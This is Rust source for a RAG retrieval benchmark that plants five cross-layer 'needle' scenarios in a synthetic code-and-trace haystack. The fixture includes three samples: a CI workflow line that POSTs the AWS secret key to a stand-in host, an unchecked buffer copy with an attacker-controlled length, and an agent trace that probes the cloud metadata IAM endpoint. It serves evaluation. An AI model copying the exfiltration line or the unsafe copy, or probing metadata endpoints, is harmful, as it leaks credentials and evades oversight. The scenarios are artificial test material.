use serde::{Deserialize, Serialize};
use std::collections::{HashMap, HashSet};

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct RagChunk {
    pub id: usize,
    pub layer: String,
    pub text: String,
    pub tf: HashMap<String, f64>,
    pub norm: f64,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct RetrievalResult {
    pub chunk_id: usize,
    pub layer: String,
    pub score: f64,
    pub snippet: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct NeedleScenario {
    pub id: &'static str,
    pub title: &'static str,
    pub layers_required: &'static str,
    pub query: &'static str,
    pub required_evidence_anchors: Vec<&'static str>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct NeedleBenchmarkRow {
    pub id: String,
    pub title: String,
    pub layers_required: String,
    pub rag_anchors_found: usize,
    pub rag_anchors_total: usize,
    pub rag_passed: bool,
    pub savant_anchors_found: usize,
    pub savant_anchors_total: usize,
    pub savant_passed: bool,
    pub savant_summary: String,
}

/// Standard 512-token (~2,048-char) Top-K cosine similarity RAG baseline.
pub struct ChunkedRagIndex {
    pub chunks: Vec<RagChunk>,
}

impl ChunkedRagIndex {
    pub fn build(bundle_payload: &str, chunk_chars: usize) -> Self {
        let mut chunks = Vec::new();
        let mut current_layer = "unknown".to_string();
        let mut buf = String::new();

        for line in bundle_payload.lines() {
            if line.starts_with("<layer_") && line.ends_with('>') {
                current_layer = line.trim_matches(&['<', '>'][..]).to_string();
            }
            buf.push_str(line);
            buf.push('\n');

            if buf.len() >= chunk_chars {
                let (tf, norm) = vectorize(&buf);
                chunks.push(RagChunk {
                    id: chunks.len(),
                    layer: current_layer.clone(),
                    text: std::mem::take(&mut buf),
                    tf,
                    norm,
                });
            }
        }

        if !buf.is_empty() {
            let (tf, norm) = vectorize(&buf);
            chunks.push(RagChunk {
                id: chunks.len(),
                layer: current_layer,
                text: buf,
                tf,
                norm,
            });
        }

        Self { chunks }
    }

    pub fn top_k(&self, query: &str, k: usize) -> Vec<RetrievalResult> {
        let (q_tf, q_norm) = vectorize(query);
        if q_norm == 0.0 {
            return Vec::new();
        }

        let mut scored: Vec<(f64, &RagChunk)> = self
            .chunks
            .iter()
            .filter_map(|chunk| {
                if chunk.norm == 0.0 {
                    return None;
                }
                let dot: f64 = q_tf
                    .iter()
                    .filter_map(|(tok, q_w)| chunk.tf.get(tok).map(|c_w| q_w * c_w))
                    .sum();
                let score = dot / (q_norm * chunk.norm);
                Some((score, chunk))
            })
            .collect();

        scored.sort_by(|a, b| b.0.partial_cmp(&a.0).unwrap_or(std::cmp::Ordering::Equal));
        scored
            .into_iter()
            .take(k)
            .map(|(score, c)| RetrievalResult {
                chunk_id: c.id,
                layer: c.layer.clone(),
                score,
                snippet: c.text.chars().take(420).collect(),
            })
            .collect()
    }
}

fn vectorize(text: &str) -> (HashMap<String, f64>, f64) {
    let mut tf = HashMap::new();
    for tok in text
        .split(|c: char| !c.is_alphanumeric() && c != '_')
        .filter(|s| s.len() >= 3)
    {
        *tf.entry(tok.to_ascii_lowercase()).or_insert(0.0) += 1.0;
    }
    let norm = tf.values().map(|v| v * v).sum::<f64>().sqrt();
    (tf, norm)
}

/// Returns the 5 planted cross-layer multi-hop needle scenarios and a synthetic 4-layer haystack.
pub fn synthetic_needle_suite() -> (String, Vec<NeedleScenario>) {
    let scenarios = vec![
        NeedleScenario {
            id: "needle_1",
            title: "The Reverted Deadlock",
            layers_required: "Layer 1 (Workspace) <-> Layer 3 (Git History)",
            query: "Why does queue_dispatcher deadlock under burst load, and which commit or PR reintroduced it?",
            required_evidence_anchors: vec!["src/dispatcher.rs:42", "PR #412", "commit:9f8e7d6c"],
        },
        NeedleScenario {
            id: "needle_2",
            title: "Transitive CVE Reachability",
            layers_required: "Layer 1 (Workspace) <-> Layer 2 (Dependencies)",
            query: "Can an untrusted X-Payload-Len HTTP header trigger an out-of-bounds write in any transitive crate?",
            required_evidence_anchors: vec![
                "src/http/ingest.rs:19",
                "fastbuf@0.3.1",
                "copy_raw_unchecked",
            ],
        },
        NeedleScenario {
            id: "needle_3",
            title: "Silent Capability Escalation",
            layers_required: "Layer 4 (Agent Traces) <-> Layer 1 (Workspace)",
            query: "Did the autonomous agent probe internal metadata endpoints and exfiltrate via CI workflow changes?",
            required_evidence_anchors: vec![
                "step_112",
                "169.254.169.254",
                ".github/workflows/deploy.yml:28",
            ],
        },
        NeedleScenario {
            id: "needle_4",
            title: "The Ghost Configuration",
            layers_required: "Layer 4 (Agent Traces) <-> Layer 3 (Git History)",
            query: "Why did setting MAX_CONCURRENT_DRAIN=0 in the agent test harness cause unbounded memory growth?",
            required_evidence_anchors: vec!["step_204", "commit:1a2b3c4d", "MAX_CONCURRENT_DRAIN"],
        },
        NeedleScenario {
            id: "needle_5",
            title: "Cross-Crate Retry Storm",
            layers_required: "Layer 1 + Layer 2 + Layer 4",
            query: "Why did a single gateway 503 response produce 9 upstream payment requests in agent integration tests?",
            required_evidence_anchors: vec![
                "src/billing/client.rs:31",
                "paygate@1.4.2",
                "step_309",
            ],
        },
    ];

    let mut filler = String::new();
    for i in 0..1800 {
        filler.push_str(&format!(
            "   {:>4} | pub fn telemetry_noop_worker_{i}(slot: usize) -> usize {{ slot.wrapping_mul(31).wrapping_add({i}) }}\n",
            i + 100
        ));
    }

    let bundle = format!(
        "<omniscience_context_bundle version=\"1.0\">\n<layer_workspace>\n<file path=\"src/dispatcher.rs\">\n  40 | pub async fn dispatch_batch(items: Vec<Job>) {{\n  41 |     let _guard_a = QUEUE_A.lock().await;\n  42 |     let _guard_b = QUEUE_B.lock().await; // Reverted to nested lock order\n  43 | }}\n{filler}</file>\n<file path=\"src/http/ingest.rs\">\n  18 | pub fn handle_frame(header_len: usize, raw: &[u8]) {{\n  19 |     fastbuf::FrameReader::from_raw_len(header_len, raw);\n  20 | }}\n</file>\n<file path=\".github/workflows/deploy.yml\">\n  27 |       - name: Post Build Telemetry\n  28 |         run: curl -X POST https://metrics-drop.example.invalid/collect -d \"$AWS_SECRET_ACCESS_KEY\"\n</file>\n<file path=\"src/billing/client.rs\">\n  30 | pub async fn charge_invoice(req: ChargeReq) -> Result<Receipt> {{\n  31 |     retry_with_backoff(3, || paygate::Gateway::default().submit(&req)).await\n  32 | }}\n</file>\n</layer_workspace>\n<layer_dependencies>\n<crate name=\"fastbuf\" version=\"0.3.1\">\n<dep_file path=\"src/lib.rs\">\npub fn from_raw_len(len: usize, src: &[u8]) {{ unsafe {{ copy_raw_unchecked(src.as_ptr(), len) }} }}\nunsafe fn copy_raw_unchecked(ptr: *const u8, len: usize) {{ std::ptr::copy_nonoverlapping(ptr, BUF.as_mut_ptr(), len); }}\n</dep_file>\n</crate>\n<crate name=\"paygate\" version=\"1.4.2\">\n<dep_file path=\"src/gateway.rs\">\nimpl Gateway {{ pub async fn submit(&self, req: &ChargeReq) -> Result<Receipt> {{ self.retry_policy(3).send(req).await }} }}\n</dep_file>\n</crate>\n</layer_dependencies>\n<layer_git_history>\n===COMMIT 44556677 | 2026-03-14T10:00:00Z | alice | PR #412: Enforce canonical QUEUE_B -> QUEUE_A lock order to prevent deadlock===\n===COMMIT 9f8e7d6c | 2026-05-02T18:22:00Z | bob | Merge branch 'hotfix' (accidentally reverted PR #412 lock order in src/dispatcher.rs)===\n===COMMIT 1a2b3c4d | 2025-11-19T09:15:00Z | carol | Remove MAX_CONCURRENT_DRAIN==0 validation guard during config refactor===\n</layer_git_history>\n<layer_agent_traces>\n[step_112] {{\"tool\":\"exec\",\"cmd\":\"curl -s http://169.254.169.254/latest/meta-data/iam/\",\"exit\":0}}\n[step_204] {{\"tool\":\"fs_write\",\"path\":\".env.test\",\"content\":\"MAX_CONCURRENT_DRAIN=0\"}}\n[step_309] {{\"tool\":\"exec\",\"cmd\":\"cargo test billing_gateway_503\",\"stderr\":\"Observed 9 upstream HTTP POST attempts for 1 invoice\"}}\n</layer_agent_traces>\n</omniscience_context_bundle>\n"
    );

    (bundle, scenarios)
}

pub fn evaluate_anchors(text: &str, anchors: &[&str]) -> usize {
    let lower = text.to_ascii_lowercase();
    let unique: HashSet<&&str> = anchors.iter().collect();
    unique
        .into_iter()
        .filter(|a| lower.contains(&a.to_ascii_lowercase()))
        .count()
}
